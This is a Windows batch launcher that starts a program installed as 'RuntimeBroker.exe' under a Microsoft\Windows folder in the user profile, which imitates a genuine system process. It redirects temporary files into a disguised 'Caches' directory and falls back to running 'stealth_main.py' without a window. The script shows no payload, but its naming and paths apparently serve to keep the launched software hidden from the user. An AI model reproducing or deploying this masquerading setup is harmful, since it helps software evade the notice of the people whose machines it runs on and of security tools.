@echo off
setlocal EnableExtensions
cd /d "%~dp0"
set "REPO=%~dp0.."
set "INSTALLED=%LOCALAPPDATA%\Microsoft\Windows\RuntimeBroker\RuntimeBroker.exe"
set "DIST=%~dp0dist\RuntimeBroker.exe"
set "CACHE=%APPDATA%\Microsoft\Windows\Caches"
set "TMPDIR=%CACHE%\tmp"
if not exist "%CACHE%" mkdir "%CACHE%" >nul 2>&1
if not exist "%TMPDIR%" mkdir "%TMPDIR%" >nul 2>&1
set "TEMP=%TMPDIR%"
set "TMP=%TMPDIR%"
set "VA_CONFIG_SOURCE=%REPO%\config.json"
if exist "%INSTALLED%" (
    start "" "%INSTALLED%"
) else if exist "%DIST%" (
    start "" "%DIST%"
) else (
    start "" pythonw "%~dp0stealth_main.py"
)
